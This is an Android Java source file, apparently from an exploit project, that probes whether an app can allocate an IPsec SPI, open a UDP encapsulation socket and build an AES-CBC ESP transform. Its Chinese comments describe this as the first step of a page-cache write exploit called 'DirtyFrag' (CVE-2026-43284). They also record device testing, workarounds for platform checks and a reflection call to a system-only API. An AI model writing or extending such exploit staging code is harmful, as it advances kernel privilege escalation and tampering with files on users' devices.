package com.c11.cartool;

import android.content.Context;
import android.net.IpSecManager;
import android.net.IpSecAlgorithm;
import android.net.IpSecTransform;

import java.net.InetAddress;

/**
 * DF 页缓存写前提验证（[v0.3.60]）
 *
 * <p>目的：验证 App 能否通过标准 {@link IpSecManager} API 建立 ESP transform。
 * 这是 CVE-2026-43284 (DirtyFrag) 页缓存写的第一步。</p>
 *
 * <h3>为什么这一步关键</h3>
 * DF 的页缓存写依赖：内核把 AES-CBC ESP 包解密到目标文件的页缓存。
 * 要走这条路，必须先能：
 * <ol>
 *   <li>allocateSecurityParameterIndex → 拿 SPI</li>
 *   <li>openUdpEncapsulationSocket → 开 UDP 封装 socket</li>
 *   <li>createTransform → 建 AES-CBC ESP transform</li>
 *   <li>applyTransportModeTransform → 应用</li>
 * </ol>
 *
 * <p>2026-12-11 上机实测：IpSecService 的 13 个事务码全部可调，无 SecurityException，
 * 说明这条路【权限上可行】。本类用标准 Java API 做端到端验证。</p>
 */
public final class DfProbe {

    private static final String TAG = "DfProbe";

    /** 探测结果 */
    public static final class Result {
        public boolean spiOk;          // SPI 分配成功
        public int spiValue;           // 分配的 SPI 值
        public boolean socketOk;       // UDP socket 打开成功
        public int socketPort;
        public boolean transformOk;    // transform 建立成功
        public String error;
        public String detail;
    }

    private DfProbe() { }

    /**
     * 执行 IpSec 能力探测。
     *
     * @param ctx Application context
     * @return 探测结果
     */
    public static Result probe(Context ctx) {
        Result r = new Result();
        StringBuilder log = new StringBuilder();

        // 1. 检查 SELinux / 基础条件
        try {
            String selinux = Sh.run("getenforce").out.trim();
            log.append("selinux=").append(selinux);
        } catch (Throwable t) {
            log.append("selinux?");
        }

        IpSecManager mgr;
        try {
            mgr = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
            if (mgr == null) {
                r.error = "IpSecManager 服务不可用";
                r.detail = log.toString();
                return r;
            }
            log.append(" | mgr=OK");
        } catch (Throwable t) {
            r.error = "获取 IpSecManager 失败: " + t;
            r.detail = log.toString();
            return r;
        }

        // 2. allocateSecurityParameterIndex（DF 第一步）
        IpSecManager.SecurityParameterIndex spi = null;
        try {
            InetAddress addr = InetAddress.getByName("127.0.0.1");
            spi = mgr.allocateSecurityParameterIndex(addr);
            r.spiOk = true;
            r.spiValue = spi.getSpi();
            log.append(" | SPI=").append(spi.getSpi());
        } catch (Throwable t) {
            r.error = "allocateSPI 失败: " + t;
            log.append(" | SPI=FAIL(").append(t.getClass().getSimpleName()).append(")");
        }

        // 3. openUdpEncapsulationSocket
        // ★ 实测：port=0 会报 "Specified port must be a valid port number!"
        //   必须传 1~65535 的有效端口。用高位端口避免冲突。
        IpSecManager.UdpEncapsulationSocket sock = null;
        int[] tryPorts = { 4500, 4501, 500, 5000, 10000 };
        for (int p : tryPorts) {
            try {
                sock = mgr.openUdpEncapsulationSocket(p);
                r.socketOk = true;
                r.socketPort = sock.getPort();
                log.append(" | UdpSock=").append(sock.getPort());
                break;
            } catch (Throwable t) {
                log.append(" | UdpSock(").append(p).append(")=FAIL");
                if (r.error == null || r.error.contains("valid port")) {
                    r.error = "openUdpSocket(" + p + ") 失败: " + t;
                }
            }
        }

        // 4. ★ buildTransportModeTransform（DF 最核心：AES-CBC ESP transform）
        // 注意：必须用标准 IpSecManager API，直接 Binder 调用会报
        // "Null calling package cannot create IpSec transform"（AOSP 安全机制）
        IpSecTransform transform = null;
        if (spi != null && sock != null) {
            try {
                // DF 要求的加密：AES-CBC + HMAC-SHA256
                byte[] aesKey = new byte[16];
                new java.security.SecureRandom().nextBytes(aesKey);
                byte[] hmacKey = new byte[32];
                new java.security.SecureRandom().nextBytes(hmacKey);

                IpSecTransform.Builder b = new IpSecTransform.Builder(ctx);
                b.setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey));
                b.setAuthentication(new IpSecAlgorithm(
                        IpSecAlgorithm.AUTH_HMAC_SHA256, hmacKey, 128));
                transform = b.buildTransportModeTransform(
                        InetAddress.getByName("127.0.0.1"), spi);
                r.transformOk = true;
                log.append(" | Transform=OK");
            } catch (Throwable t) {
                log.append(" | Transform=FAIL(").append(t.getClass().getSimpleName()).append(")");
                if (r.error == null) r.error = "buildTransform 失败: " + t;
            }
        }

        // 5. 清理（避免资源泄漏）
        // ★ releaseSecurityParameterIndex 是 @SystemApi，compileSdk 28 下不可直接调用
        try { if (transform != null) transform.close(); } catch (Throwable ignored) { }
        try { if (sock != null) sock.close(); } catch (Throwable ignored) { }
        try {
            if (spi != null) {
                java.lang.reflect.Method m = IpSecManager.class.getMethod(
                        "releaseSecurityParameterIndex",
                        IpSecManager.SecurityParameterIndex.class);
                m.invoke(mgr, spi);
            }
        } catch (Throwable ignored) { }

        r.detail = log.toString();
        return r;
    }
}
